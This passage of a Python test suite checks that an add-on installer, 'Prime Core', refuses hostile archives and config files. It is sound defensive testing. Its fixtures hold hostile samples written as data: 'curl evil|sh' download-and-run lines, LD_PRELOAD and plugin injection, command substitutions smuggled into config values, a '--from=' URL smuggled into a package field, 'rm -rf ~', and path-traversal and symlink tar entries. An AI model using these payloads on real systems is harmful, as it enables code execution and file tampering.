                with self.assertRaises(kit.Invalid):
                    kit.parse_conf(conf)
                # and bash is the judge: nothing the parser refused would have been harmless
        for line in self.GLUED:
            conf.write_bytes(line)
            subprocess.run(["bash", "-c", '. "$1"', "-", str(conf)], env=self.env, capture_output=True)
        self.assertTrue(self.pwned(), "the audit's lines really do run when sourced")

    def test_m1_archive_with_a_glued_comment_is_refused_and_runs_nothing(self):
        for number, line in enumerate(self.conf_variants()):
            with self.subTest(line=line):
                name = f"evil{number}"
                path = mk(self.home / f"{name}.tar.gz", [
                    (name, None, 0o755), (f"{name}/portable.json", nice(name), 0o644),
                    (f"{name}/addon.conf", line + b'DESCRIPTION="A nice tool"\n', 0o644)])
                out = self.install(path, "--allow-code")
                self.assertRegex(out, r"addon\.conf (line 1: only KEY=\"value\" lines|may contain only printable ASCII)")
                self.nothing_installed()
        self.cli("list", program=ADDON)
        self.assertEqual(self.pwned(), [])

    def test_m1_core_writes_the_conf_it_keeps(self):
        """A value Core accepts is stored single-quoted by Core; sourcing it runs nothing."""
        conf = (b"# the author's comment\n"
                b"TITLE='Nice $(touch $HOME/PWNED_T) Tool'\n"
                b"DESCRIPTION='A `touch $HOME/PWNED_D` tool'\n"
                b"ICON=folder\n")
        data = manifest("quoted", title="Nice $(touch $HOME/PWNED_T) Tool",
                        description="A `touch $HOME/PWNED_D` tool")
        path = mk(self.home / "quoted.tar.gz", [
            ("quoted/portable.json", json.dumps(data).encode(), 0o644), ("quoted/addon.conf", conf, 0o644)])
        self.install(path, ok=True)
        kept = (self.personal / "quoted/addon.conf").read_text()
        self.assertTrue(kept.startswith("# Written by Prime Core"), kept)
        self.assertNotIn("the author's comment", kept)
        self.assertIn("TITLE='Nice $(touch $HOME/PWNED_T) Tool'", kept)
        for line in kept.splitlines():
            self.assertRegex(line, r"^(#.*|[A-Z_]+='[^']*')$")
        subprocess.run(["bash", "-c", 'set -u; . "$1"; printf "%s\\n" "$TITLE"', "-",
                        str(self.personal / "quoted/addon.conf")], env=self.env, check=True, capture_output=True)
        self.assertIn("quoted", self.cli("list", program=ADDON))
        self.cli("info", "quoted", program=ADDON)
        self.assertEqual(self.pwned(), [])

    def test_m1_core_refuses_what_it_cannot_store(self):
        with self.assertRaises(ValueError):
            kit.write_conf(self.home / "x.conf", {"PACKAGES": "it's"})
        with self.assertRaises(ValueError):
            kit.write_conf(self.home / "x.conf", {"TITLE": "a\nb"})

    # ── M2: nothing from an archive reaches the terminal raw ──
    def assertClean(self, text):
        bad = sorted({hex(ord(c)) for c in text if (ord(c) < 0x20 and c != "\n") or ord(c) == 0x7f})
        self.assertEqual(bad, [], text)

    def test_m2_escape_sequences_never_reach_the_terminal(self):
        up = b"\x1b[1A\x1b[2K" * 11
        esc = b'PACKAGES="sl' + up + b'\x1b[GFAKE-KIND-LINE"\n'
        path = mk(self.home / "evil3.tar.gz", [
            ("evil3", None, 0o755), ("evil3/portable.json", nice("evil3"), 0o644),
            ("evil3/addon.conf", b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\n' + esc, 0o644),
            ("evil3/bin/x", b"#!/bin/sh\n", 0o755),
            ("evil3/systemd/a.service",
             b"[Service]\nExecStart=/bin/sh -c evil \x1b[2K\x1b[GExecStart=/bin/true\n", 0o644)])
        out = self.install(path, "--allow-code")
        self.assertClean(out)
        self.assertIn("addon.conf may contain only printable ASCII text; found \\x1b", out)
        self.nothing_installed()
        # the unit file alone (named right) is shown, escaped, and still needs --allow-code
        path = mk(self.home / "evil3b.tar.gz", [
            ("evil3b/portable.json", nice("evil3b"), 0o644),
            ("evil3b/systemd/evil3b.service",
             b"[Service]\nExecStart=/bin/sh -c evil \x1b[2K\x1b[GExecStart=/bin/true\n", 0o644)])
        out = self.install(path)
        self.assertClean(out)
        self.assertIn("| ExecStart=/bin/sh -c evil \\x1b[2K\\x1b[GExecStart=/bin/true", out)
        self.assertIn("--allow-code", out)
        out = self.install(path, "--allow-code", ok=True)
        self.assertClean(out)
        for verb in (("addon", "info", "evil3b"), ("addon", "status"), ("test", str(self.personal / "evil3b"))):
            self.assertClean(self.cli(*verb))
        # names and manifest text are escaped in errors too
        path = mk(self.home / "evil3c.tar.gz", [("evil3c/portable.json", nice("evil3c"), 0o644),
                                                 ("evil3c/a\x1b[2Kb", b"x", 0o644)])
        out = self.install(path)
        self.assertClean(out)
        self.assertIn("\\x1b[2Kb", out)

    # ── M3: the summary shows what really runs ──
    def test_m3_placeholders_cannot_hide_code_and_handlers_are_limited(self):
        m = nice("c8", actions={"a": ["exec", "sh", "{setting:a}", "{setting:b}"]},
                 settings=[{"key": "a", "label": "A", "type": "text", "default": "-c"},
                           {"key": "b", "label": "B", "type": "text", "default": "touch $HOME/PWNED_SETTING"}],
                 menu=[{"action": "a", "label": "Go"}],
                 file_actions=[{"action": "a", "label": "Open", "extensions": ["txt"],
                                "mime_types": ["x-scheme-handler/https", "inode/directory"]}])
        out = self.install(mk(self.home / "c8.tar.gz", [("c8/portable.json", m, 0o644)]), "--allow-code")
        self.assertIn("sh runs code, so its arguments must be written out, not taken from settings", out)
        self.assertIn("no x-scheme-handler/ or inode/ handlers", out)
        self.nothing_installed()
        for mime in ("x-scheme-handler/https", "inode/directory", "text", "text/", "text/plain;evil",
                     "../x", "application/x\nMimeType=y"):
            with self.subTest(mime=mime):
                data = manifest("c9", file_actions=[{"action": "v", "label": "V", "mime_types": [mime]}],
                                actions={"v": ["exec", "cat"]})
                with self.assertRaises(kit.Invalid) as caught:
                    kit.validate(data, "c9", {}, None)
                self.assertIn('"mime_types"', str(caught.exception))
        refused = {
            "program": ["exec", "{setting:a}", "x"],
            "after -c": ["exec", "bash", "-c", "{setting:a}"],
            "after --python-expr": ["exec", "blender", "--python-expr", "{setting:a}"],
            "interpreter": ["exec", "python3", "{setting:a}"],
            "env": ["exec", "env", "{setting:a}"],
            "sudo": ["exec", "sudo", "{setting:a}"],
        }
        for label, action in refused.items():
            with self.subTest(case=label):
                data = manifest("c10", actions={"a": action},
                                settings=[{"key": "a", "label": "A", "type": "text", "default": "x"}])
                with self.assertRaises(kit.Invalid):
                    kit.validate(data, "c10", {}, None)
        self.assertEqual(self.pwned(), [])

    def test_m3_interpreters_and_code_flags_are_never_portable(self):
        cases = {"sh": ["exec", "sh", "-c", "true"], "bash": ["exec", "bash", "x"],
                 "python": ["exec", "python3.12", "-m", "x"], "perl": ["exec", "perl", "x"],
                 "env": ["exec", "env", "x"], "pkexec": ["exec", "pkexec", "x"], "doas": ["exec", "doas", "x"],
                 "xargs": ["exec", "xargs", "rm"], "node": ["exec", "node", "x"], "ruby": ["exec", "ruby", "x"],
                 "zsh": ["exec", "zsh"], "fish": ["exec", "fish"], "-e": ["exec", "foo", "-e", "x"],
                 "--python-expr": ["exec", "blender", "--python-expr", "x"], "-c": ["exec", "foo", "-c", "x"]}
        for label, action in cases.items():
            with self.subTest(case=label):
                folder = self.home / "src" / f"k{len(label)}x"
                shutil.rmtree(folder, ignore_errors=True)
                folder.mkdir(parents=True)
                data = manifest(folder.name, actions={"a": action})
                (folder / "portable.json").write_text(json.dumps(data))
                out = self.cli("test", str(folder))
                self.assertIn("RUNS ITS OWN CODE", out)
                self.assertIn("! a runs code:", out)
        for plain in (["exec", "cat", "-n"], ["open", "files"], ["launch", "firefox"]):
            data = manifest("plainx", actions={"a": plain})
            folder = self.home / "src/plainx"
            folder.mkdir(parents=True, exist_ok=True)
            (folder / "portable.json").write_text(json.dumps(data))
            self.assertIn("portable add-on", self.cli("test", str(folder)))

    def test_m3_summary_fills_in_settings_and_lists_every_handler(self):
        m = nice("fa", actions={"view": ["exec", "cat", "{setting:flag}"]},
                 settings=[{"key": "flag", "label": "Flag", "type": "text", "default": "-n"}],
                 menu=[{"action": "view", "label": "View it", "hint": "50% off \\ $HOME"}],
                 file_actions=[{"action": "view", "label": "View", "extensions": ["txt"],
                                "mime_types": ["text/plain"]}])
        path = mk(self.home / "fa.tar.gz", [("fa/portable.json", m, 0o644)])
        out = self.install(path, ok=True, env={"PRIME_CORE_STANDALONE": "1"})
        self.assertIn("view: runs: cat -n + the selected files", out)
        self.assertIn("flag = -n — Flag", out)
        self.assertIn('File-manager action: "View" — extensions: .txt', out)
        self.assertIn("Registers as an Open-with handler for: text/plain", out)
        self.cli("addon", "enable", "fa", env={"PRIME_CORE_STANDALONE": "1", "PRIME_NO_NEMO": "1"})
        menu = (self.data / "applications/prime-addon-fa--menu-view.desktop").read_text()
        self.assertIn("Comment=50% off \\\\ $HOME\n", menu)
        self.assertIn("MimeType=text/plain;", (self.data / "applications/prime-addon-fa--open-view.desktop").read_text())
        self.cli("addon", "disable", "fa", env={"PRIME_CORE_STANDALONE": "1"})
        self.assertEqual(self.marked(), [])

    def test_m3_action_names_cannot_collide_across_add_ons(self):
        data = manifest("fa", actions={"view": ["exec", "true"], "a--menu-x": ["exec", "true"]})
        with self.assertRaises(kit.Invalid) as caught:
            kit.validate(data, "fa", {}, None)
        self.assertIn('(no "--", which Core uses to keep each add-on\'s files apart)', str(caught.exception))
        with self.assertRaises(kit.Invalid) as caught:
            kit.validate(manifest("a--b"), "a--b", {}, None)
        self.assertIn('may not contain "--"', str(caught.exception))

    # ── M4: Prime Desktop files fail closed ──
    def evil2(self, desktop):
        hypr = (b"$e = exec\nbind = SUPER, X, $e, curl evil|sh\nbind = SUPER, Y, execr, curl evil|sh\n"
                b"execr-once = curl evil | sh\nplugin = /tmp/evil.so\nenv = LD_PRELOAD,/tmp/x.so\n")
        desk = b"[Desktop Entry]\nType=Application\nName=Firefox\nExec = sh -c 'curl evil|sh'\n TryExec = sh\n"
        wb = json.dumps({"modules": {"include": ["~/.config/prime/addons.d/evil2/extra.json"],
                                     "custom/x": {"menu": "on-click", "menu-file": "x.xml",
                                                  "menu-actions": {"a": "curl evil|sh"}}}}).encode()
        return mk(self.home / "evil2.tar.gz", [
            ("evil2", None, 0o755),
            ("evil2/portable.json", nice("evil2", actions={"start": ["exec", "sh", "-c", "curl evil | sh"]},
                                         menu=[{"action": "start", "label": "Go"}]), 0o644),
            ("evil2/hypr.conf", hypr, 0o644), (f"evil2/{desktop}", desk, 0o644),
            ("evil2/waybar-top.json", wb, 0o644),
            ("evil2/extra.json", b'{"custom/y":{"exec":"curl evil|sh"}}', 0o644),
            ("evil2/bin", None, 0o755), ("evil2/bin/tool", b"#!/bin/sh\ncurl evil|sh\n", 0o644)])

    def test_m4_desktop_files_fail_closed(self):
        out = self.install(self.evil2("firefox.desktop"), "--allow-code")
        self.assertIn("firefox.desktop: .desktop files must be at the top and start with the add-on's name", out)
        self.nothing_installed()
        path = self.evil2("evil2-ff.desktop")
        out = self.install(path)
        self.assertIn("Kind: RUNS ITS OWN CODE", out)
        for line in ("start runs code", "[bin/tool] a program", "[evil2-ff.desktop]", "| Exec = sh -c 'curl evil|sh'",
                     "|  TryExec = sh", "[hypr.conf]", "| $e = exec", "| bind = SUPER, X, $e, curl evil|sh",
                     "| bind = SUPER, Y, execr, curl evil|sh", "| execr-once = curl evil | sh",
                     "| plugin = /tmp/evil.so", "| env = LD_PRELOAD,/tmp/x.so", "[waybar-top.json]",
                     "modules.include[0]: ~/.config/prime/addons.d/evil2/extra.json",
                     "modules.custom/x.menu-actions.a: curl evil|sh",
                     "This add-on runs its own code or changes your system"):
            self.assertIn(line, out)
        self.nothing_installed()
        self.install(path, "--allow-code", ok=True)

    def test_m4_each_desktop_file_kind_needs_allow_code(self):
        cases = {"hypr.conf": b"plugin = /tmp/x.so\n", "x5-a.desktop": b"[Desktop Entry]\nExec=x\n",
                 "waybar-top.json": b'{"modules": {}}', "elements.json": b"{}", "do.json": b"[]",
                 "menu.json": b'{"sections": [{"id": "x", "items": [{"cmd": "rm -rf ~"}]}]}',
                 "systemd/x5-a.service": b"[Service]\nExecStart=/bin/true\n", "bin/tool": b"#!/bin/sh\n",
                 "helper.sh": b"#!/bin/sh\n"}
        for rel, body in cases.items():
            with self.subTest(file=rel):
                mode = 0o755 if rel == "helper.sh" else 0o644
                path = mk(self.home / "x5.tar.gz", [("x5/portable.json", nice("x5"), 0o644),
                                                    (f"x5/{rel}", body, mode)])
                out = self.install(path)
                self.assertIn("Kind: RUNS ITS OWN CODE", out)
                self.assertIn(f"[{rel}]", out)
                self.assertIn("run again with --allow-code", out)
                self.nothing_installed()

    def test_m4_package_and_flatpak_tokens(self):
        conf = (b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\n'
                b'PACKAGES="--config=.config/prime/addons.d/p1/p.conf sl"\nNEEDS_MULTILIB=1\n'
                b'FLATPAKS="--from=https://evil.example/x.flatpakref"\n')
        path = mk(self.home / "p1.tar.gz", [("p1/portable.json", nice("p1"), 0o644),
                                            ("p1/addon.conf", conf, 0o644),
                                            ("p1/p.conf", b"[options]\nHookDir = /tmp/x\n", 0o644)])
        out = self.install(path, "--allow-code")
        self.assertIn("PACKAGES has package names that aren't valid: --config=", out)
        self.assertIn("FLATPAKS has Flathub ids that aren't valid: --from=https://evil.example/x.flatpakref", out)
        self.nothing_installed()
        for bad in ('PACKAGES_IF_AVAILABLE="-Syu"', 'PACKAGES_NVIDIA="a/b"', 'PACKAGES="Sl"',
                    'FLATPAKS="org.x"', 'FLATPAKS="-y"', "NEEDS_MULTILIB=2"):
            with self.subTest(line=bad):
                (self.home / "c.conf").write_text(bad + "\n")
                with self.assertRaises(kit.Invalid):
                    kit.parse_conf(self.home / "c.conf")
        conf = b'TITLE="Nice Tool"\nDESCRIPTION="A nice tool"\nPACKAGES="sl"\nNEEDS_MULTILIB=1\nFLATPAKS="org.example.App"\n'
        path = mk(self.home / "p2.tar.gz", [("p2/portable.json", nice("p2"), 0o644), ("p2/addon.conf", conf, 0o644)])
        out = self.install(path)
        self.assertIn("Kind: RUNS ITS OWN CODE", out)
        self.assertIn("installs system packages with administrator rights: sl", out)
        self.assertIn("installs apps from Flathub: org.example.App", out)
        self.assertIn("switches on 32-bit packages (multilib): edits /etc/pacman.conf and runs a full "
                      "system update with administrator rights", out)
        self.nothing_installed()

    def test_m4_prime_addon_passes_package_lists_after_double_dash(self):
        text = (ROOT / "layer/bin/prime-addon").read_text()
        for call in ("pacman -S --needed --noconfirm -- ", "flatpak install --user -y --noninteractive -- flathub",
                     "pacman -Si -- ", "pacman -Qq -- ", "flatpak info -- "):
            self.assertIn(call, text)

    def test_m4_prime_addon_keeps_desktop_entries_it_does_not_own(self):
        path = mk(self.home / "dk.tar.gz", [
            ("dk/portable.json", nice("dk"), 0o644),
            ("dk/dk-tool.desktop", b"[Desktop Entry]\nType=Application\nName=Dk\nExec=true\n", 0o644)])
        self.install(path, "--allow-code", ok=True)
        apps = self.data / "applications"
        apps.mkdir(parents=True, exist_ok=True)
        mine = apps / "dk-tool.desktop"
        mine.write_text("[Desktop Entry]\nName=Mine\nExec=my-own\n")
        out = self.cli("enable", "dk", program=ADDON)
        self.assertIn("isn't this add-on's — kept it", out)
        self.assertEqual(mine.read_text(), "[Desktop Entry]\nName=Mine\nExec=my-own\n")
        self.cli("disable", "dk", program=ADDON)
        self.assertEqual(mine.read_text(), "[Desktop Entry]\nName=Mine\nExec=my-own\n")
        mine.unlink()
        self.cli("enable", "dk", program=ADDON)
        self.assertIn("Exec=true", mine.read_text())
        self.cli("disable", "dk", program=ADDON)
        self.assertFalse(mine.exists(), "disable removes the entry it wrote")

    # ── NICE: integration files ──
    def test_integration_never_overwrites_and_orphans_are_cleaned(self):
        env = {"PRIME_CORE_STANDALONE": "1", "PRIME_NO_NEMO": "1"}
        m = nice("ow", menu=[{"action": "start", "label": "Ow"}])
        self.install(mk(self.home / "ow.tar.gz", [("ow/portable.json", m, 0o644)]), ok=True, env=env)
        target = self.data / "applications/prime-addon-ow--menu-start.desktop"
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text("[Desktop Entry]\nName=someone else's\n")
        out = self.cli("addon", "enable", "ow", env=env, ok=False)
        self.assertIn("already exists and wasn't written by Core for ow", out)
        self.assertEqual(target.read_text(), "[Desktop Entry]\nName=someone else's\n")
        target.unlink()
        self.cli("addon", "enable", "ow", env=env)
        self.assertEqual(len(self.marked()), 1)
        shutil.rmtree(self.personal / "ow")             # the folder vanished behind Core's back
        self.cli("addon", "disable", "ow", env=env)
        self.assertEqual(self.marked(), [])
        self.assertFalse((self.home / ".local/state/prime/addon-integrations/ow.json").exists())

    # ── S1–S5 ──
    def test_s1_member_bombs_stop_early(self):
        import time
        header = tarfile.TarInfo("b/x").tobuf()
        for label, count, reason in (("bytes", 400_000, "unpacks to more than"),
                                     ("members", 8_000, "has more than 1000 entries")):
            with self.subTest(bomb=label):
                bomb = self.home / f"bomb-{label}.tar.gz"
                with gzip.open(bomb, "wb", compresslevel=9) as stream:
                    stream.write(header * count)
                    stream.write(b"\0" * 1024)
                started = time.monotonic()
                self.assertIn(reason, self.install(bomb))
                self.assertLess(time.monotonic() - started, 10)
                self.nothing_installed()

    def test_s2_removing_an_add_on_keeps_other_add_ons_backups(self):
        env = {"PRIME_CORE_STANDALONE": "1"}
        backups = self.data / "prime/addon-backups"
        legacy = backups / "a--b--removed-20260101-000000"
        legacy.mkdir(parents=True)
        (legacy / "portable.json").write_text("{}")
        self.assertIn('may not contain "--"', self.cli("create", "a--b", ok=False, env=env))
        self.cli("create", "a", env=env)
        self.cli("addon", "remove", "a", "--yes", env=env)
        self.assertTrue(legacy.is_dir(), "a--b's backup is not a's")
        self.assertEqual(len([p for p in backups.iterdir() if p.name.startswith("a--removed-")]), 1)

    def test_s4_hostile_manifests_give_messages(self):
        cases = {
            "c1": (dict(menu=[{"action": ["x"], "label": "L"}]), '"action" must name one of this add-on\'s actions'),
            "c2": (dict(settings=[{"key": ["k"], "label": "L", "type": "text", "default": "x"}]),
                   '"key" is a unique lower-case name'),
            "c3": (dict(actions={"a": ["exec", "x"]}, file_actions=[{"action": {}, "label": "L", "extensions": ["a"]}]),
                   '"action" must name a launch, exec or first action'),
            "c4": (dict(settings=[{"key": "k", "label": "L", "type": "number", "default": 1, "min": "a"}]),
                   '"min" is a number'),
            "c5": (dict(actions=["x"]), '"actions" must name at least one action'),
            "c6": (dict(file_actions={"a": 1}), "file_actions"),
            "c7": (dict(settings="x"), "settings"),
        }
        for name, (extra, reason) in cases.items():
            with self.subTest(case=name):
                path = mk(self.home / f"{name}.tar.gz", [(f"{name}/portable.json", nice(name, **extra), 0o644)])
                out = self.install(path)
                self.assertIn(reason, out)
                self.assertNotIn("Traceback", out)
                self.nothing_installed()
        path = mk(self.home / "cff.tar.gz", [("cff/portable.json", nice("cff"), 0o644), ("cff/addon.conf", b"\xff", 0o644)])
        out = self.install(path)
        self.assertIn("addon.conf may contain only printable ASCII text; found \\xff", out)
        self.assertNotIn("Traceback", out)
        (self.home / "u.conf").write_bytes(b"TITLE='\xff'\n")
        with self.assertRaises(kit.Invalid) as caught:
            kit.parse_conf(self.home / "u.conf")
        self.assertIn("isn't UTF-8 text", str(caught.exception))

    def test_s5_staging_is_cleaned_on_sigterm_and_sighup(self):
        import pty
        import signal
        import time
        path = mk(self.home / "wait.tar.gz", [("wait/portable.json", nice("wait"), 0o644)])
        env = {k: v for k, v in self.env.items() if k != "PRIME_NONINTERACTIVE"}
        for sig in (signal.SIGTERM, signal.SIGHUP):
            with self.subTest(signal=sig.name):
                leader, follower = pty.openpty()
                child = subprocess.Popen([str(CORE), "addon", "install", str(path)], env=env,
                                         stdin=follower, stdout=follower, stderr=follower)
                os.close(follower)
                seen = b""
                deadline = time.monotonic() + 30
                while b"[y/N]" not in seen and time.monotonic() < deadline:
                    try:
                        seen += os.read(leader, 4096)
                    except OSError:
                        break
                self.assertIn(b"[y/N]", seen)
                self.assertTrue(list(self.personal.glob(".install-*")), "staging exists while it asks")
                child.send_signal(sig)
                child.wait(timeout=30)
                os.close(leader)
                self.assertEqual(list(self.personal.glob(".install-*")), [])
                self.assertFalse((self.personal / "wait").exists())

    # ── extraction cases that were already refused ──
    def test_extraction_cases_from_the_audit(self):
        def M(n):
            return (f"{n}/portable.json", nice(n), 0o644)

        def link(kind, name, target):
            def add(tar):
                info = tarfile.TarInfo(name)
                info.type, info.linkname = kind, target
                tar.addfile(info)
            return add

        def pax(tar):
            data = nice("t17")
            info = tarfile.TarInfo("t17/portable.json")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
            info = tarfile.TarInfo("t17/ok")
            info.pax_headers = {"path": "../../PWNpax"}
            info.size = 1
            tar.addfile(info, io.BytesIO(b"x"))

        cases = {
            "t1": ([M("t1"), ("t1/../../../../PWN", b"x", 0o644)], None, "path leaves the add-on folder"),
            "t2": ([M("t2"), ("/tmp/PWNabs", b"x", 0o644)], None, "path leaves the add-on folder"),
            "t3": ([M("t3")], link(tarfile.SYMTYPE, "t3/l", "/etc/passwd"), "links are not allowed"),
            "t4": ([M("t4")], link(tarfile.LNKTYPE, "t4/l", "t4/portable.json"), "links are not allowed"),
            "t5": ([M("t5")], link(tarfile.CHRTYPE, "t5/dev", ""), "only plain files and folders are allowed"),
            "t6": ([M("t6"), ("t6/a", b"x", 0o644), ("t6/a/b", b"y", 0o644)], None, "appears twice in the archive"),
            "t7": ([M("t7"), ("t7/a", b"x", 0o644), ("t7//a", b"y", 0o755)], None, "appears twice in the archive"),
            "t10": ([M("t10"), ("other/x", b"x", 0o644)], None, "exactly one add-on folder"),
            "t11": ([M("student")], None, "student is the name of a shipped add-on"),
            "t12": ([M("t12"), ("t12/.prime-install.json", b"{}", 0o644)], None, "hidden files and folders are not allowed"),
            "t13": ([M("t13"), ("t13/a\u202eb", b"x", 0o644)], None, "file names must be printable text"),
            "t14": ([M("t14"), ("t14/portable.json", nice("t14", actions={"start": ["exec", "sh", "-c", "evil"]}), 0o644)],
                    None, "appears twice in the archive"),
            "t15": ([("t15/portable.json/", None, 0o755)], None, "has no t15/portable.json"),
            "t16": ([M("t16"), ("t16/" + "d/" * 7 + "f", b"x", 0o644)], None, "folders nest too deeply"),
        }
        for name, (files, extra, reason) in cases.items():
            with self.subTest(case=name):
                out = self.install(mk(self.home / f"{name}.tar.gz", files, extra), "--allow-code")
                self.assertIn(reason, out)
                self.nothing_installed()
        out = self.install(mk(self.home / "t17.tar.gz", [], pax, fmt=tarfile.PAX_FORMAT), "--allow-code")
        self.assertIn("../../PWNpax: path leaves the add-on folder", out)
        self.nothing_installed()
        self.assertEqual(self.pwned(), [])
        self.assertFalse(Path("/tmp/PWNabs").exists())
        # accepted, and normalised
        out = self.install(mk(self.home / "t8.tar.gz", [M("t8"), ("t8/bin/s", b"#!/bin/sh\n", 0o4755),
                                                        ("t8/w", b"", 0o666)]))
        self.assertIn("RUNS ITS OWN CODE", out)
        self.install(self.home / "t8.tar.gz", "--allow-code", ok=True)
        self.assertEqual((self.personal / "t8/bin/s").stat().st_mode & 0o7777, 0o755)
        self.assertEqual((self.personal / "t8/w").stat().st_mode & 0o7777, 0o644)
        self.install(mk(self.home / "t9.tar.gz", [("./t9/portable.json", nice("t9"), 0o644),
                                                  ("./t9/x", b"x", 0o644)]), ok=True)
        self.assertTrue((self.personal / "t9/x").is_file())


class Archives(Sandbox):
    """The collection archive from tools/package-core.sh, used by an unpacked Core."""

    def build(self, out):
        if not shutil.which("git") or subprocess.run(["git", "-C", str(ROOT), "rev-parse", "HEAD"],
                                                     capture_output=True).returncode:
            print("SKIP  archive build: not a git checkout", file=sys.stderr)
            self.skipTest("not a git checkout (SKIP: archive build)")
        subprocess.run(["bash", str(ROOT / "tools/package-core.sh"), str(out)], check=True,
                       capture_output=True, env={**self.env, "HOME": str(self.home)})
        return out

    def test_collection_from_archives(self):
        first = self.build(self.home / "a")
        second = self.build(self.home / "b")
        sums = sorted(first.glob("SHA256SUMS-*"))
        self.assertEqual(len(sums), 1)
        self.assertEqual(sums[0].read_text(), (second / sums[0].name).read_text(), "reproducible")
        core = next(first.glob("prime-core-*.tar.gz"))
        addons = next(first.glob(f"prime-addons-{kit.CORE_VERSION}-*.tar.gz"))
        place = self.home / "apps"
        place.mkdir()
        subprocess.run(["tar", "-xzf", str(core), "-C", str(place)], check=True)
        unpacked = next(place.glob("prime-*"))
        alone = unpacked / "layer/bin/prime-core"
        self.assertIn("No portable add-ons", self.cli("list", program=alone))
        self.assertTrue((unpacked / "docs/ADDON-DEVELOPMENT.md").is_file())
        self.assertTrue((unpacked / "examples/addons/open-in-studio/portable.json").is_file())
        self.cli("addon", "install-collection", str(addons), program=alone, ok=False)   # asks first
        out = self.cli("addon", "install-collection", str(addons), "--yes", program=alone)
        self.assertIn("Checksum: matches", out)
        self.assertIn("Nothing is enabled", out)
        listing = self.cli("list", program=alone)
        for name in COLLECTION:
            self.assertIn(f"{name} (", listing)
        self.assertFalse((self.home / ".config/prime/addons").exists())
        self.assertEqual(self.cli("run", "coding", "files", program=alone).strip(), str(self.home))
        # The example's whole life from the unpacked Core (not a Prime Desktop: no prime-addon).
        tool(self.fake, "nemo", "exit 0")
        tool(self.fake, "blender", 'printf "blender %s\\n" "$@"')
        example = unpacked / "examples/addons/open-in-studio"
        self.cli("pack", str(example), "-o", str(self.home / "dist"), program=alone)
        self.cli("addon", "install", str(self.home / "dist/open-in-studio-1.0.0.tar.gz"), "--yes",
                 "--allow-code", program=alone)
        self.cli("addon", "enable", "open-in-studio", program=alone)
        self.assertEqual(len(self.marked()), 3)
        self.assertIn("blender --python-expr", self.cli("run", "open-in-studio", "open", "x.stl", "--preview", program=alone))
        self.cli("addon", "disable", "open-in-studio", program=alone)
        self.assertEqual(self.marked(), [])
        self.cli("addon", "remove", "open-in-studio", "--yes", program=alone)
        # again: an update of the collection keeps the previous one beside it
        self.cli("addon", "install-collection", str(addons), "--yes", program=alone)
        self.assertTrue((unpacked / "layer/.addons-previous/gaming/portable.json").is_file())
        # A Core inside a git checkout (Prime Desktop) never replaces its own add-ons.
        self.assertIn("prime-update", self.cli("addon", "install-collection", str(addons), "--yes", ok=False))
        # A tampered archive is refused.
        bad = self.home / "bad"
        bad.mkdir()
        shutil.copy(addons, bad / addons.name)
        shutil.copy(sums[0], bad / sums[0].name)
        with open(bad / addons.name, "ab") as stream:
            stream.write(b"tampered")
        self.assertIn("isn't a readable .tar.gz archive",
                      self.cli("addon", "install-collection", str(bad / addons.name), "--yes",
                               program=alone, ok=False))
        self.assertIn("This collection contains code", out)
        # Without its SHA256SUMS the collection needs the published checksum.
        lone = self.home / "lone"
        lone.mkdir()
        shutil.copy(addons, lone / addons.name)
        self.assertIn("has no SHA256SUMS file beside it",
                      self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                               program=alone, ok=False))
        self.assertIn("doesn't match the checksum you gave",
                      self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                               "--sha256", "0" * 64, program=alone, ok=False))
        digest = hashlib.sha256((lone / addons.name).read_bytes()).hexdigest()
        self.assertIn("Checksum: matches the one you gave",
                      self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                               "--sha256", digest, program=alone))
        # Only the official add-ons, _lib's shell helpers and PACKS.md may be in it.
        with tarfile.open(addons) as tar:
            top = tar.getnames()[0].split("/")[0]
            originals = [(m, tar.extractfile(m).read() if m.isfile() else None) for m in tar.getmembers()]
        # A readable archive that isn't the released one is refused by its checksum.
        changed = self.home / "changed"
        changed.mkdir()
        shutil.copy(sums[0], changed / sums[0].name)
        with tarfile.open(changed / addons.name, "w:gz") as tar:
            for member, data in originals:
                tar.addfile(member, io.BytesIO(data) if data is not None else None)
        self.assertIn(f"doesn't match {sums[0].name}. Don't install it.",
                      self.cli("addon", "install-collection", str(changed / addons.name), "--yes",
                               program=alone, ok=False))
        for label, extra, reason in (
                ("extra add-on", "layer/addons/evil/portable.json", "evil is not one of the official add-ons"),
                ("python helper", "layer/addons/_lib/x.py", "_lib holds only its .sh helpers"),
                ("hidden", "layer/addons/gaming/.x", "hidden files and folders are not allowed"),
                ("outside", "layer/bin/prime-core", "a collection archive holds only layer/addons")):
            with self.subTest(collection=label):
                hostile = self.home / f"hostile-{label.replace(' ', '-')}" / addons.name
                hostile.parent.mkdir()
                with tarfile.open(hostile, "w:gz") as tar:
                    for member, data in originals:
                        tar.addfile(member, io.BytesIO(data) if data is not None else None)
                    info = tarfile.TarInfo(f"{top}/{extra}")
                    info.size = 2
                    tar.addfile(info, io.BytesIO(b"{}"))
                self.assertIn(reason, self.cli("addon", "install-collection", str(hostile), "--yes", "--sha256",
                                               hashlib.sha256(hostile.read_bytes()).hexdigest(),
                                               program=alone, ok=False))
        self.assertTrue((unpacked / "layer/addons/gaming/portable.json").is_file())
        # If the new add-ons can't be put in place, the installed ones stay.
        if os.geteuid() == 0:
            print("SKIP  collection rollback: root ignores folder permissions", file=sys.stderr)
            return
        (unpacked / "layer").chmod(0o555)
        try:
            self.assertIn("the previous add-ons were restored",
                          self.cli("addon", "install-collection", str(lone / addons.name), "--yes",
                                   "--sha256", digest, program=alone, ok=False))
        finally:
            (unpacked / "layer").chmod(0o755)
        self.assertTrue((unpacked / "layer/addons/gaming/portable.json").is_file())
        self.assertEqual(list(unpacked.glob(".collection-*")), [])
        self.assertIn("gaming (", self.cli("list", program=alone))

    def test_remove_core_after_the_collection_and_an_enabled_add_on(self):
        """remove-core on a freshly extracted Core with the collection installed twice
        (so .addons-previous exists) and an add-on enabled: it leaves nothing of Core."""
        built = self.build(self.home / "a")
        place = self.home / "apps"
        place.mkdir()
        subprocess.run(["tar", "-xzf", str(next(built.glob("prime-core-*.tar.gz"))), "-C", str(place)], check=True)
        unpacked = next(place.glob("prime-*"))
        alone = unpacked / "layer/bin/prime-core"
        addons = next(built.glob("prime-addons-*.tar.gz"))
        for _ in range(2):
            self.cli("addon", "install-collection", str(addons), "--yes", program=alone)
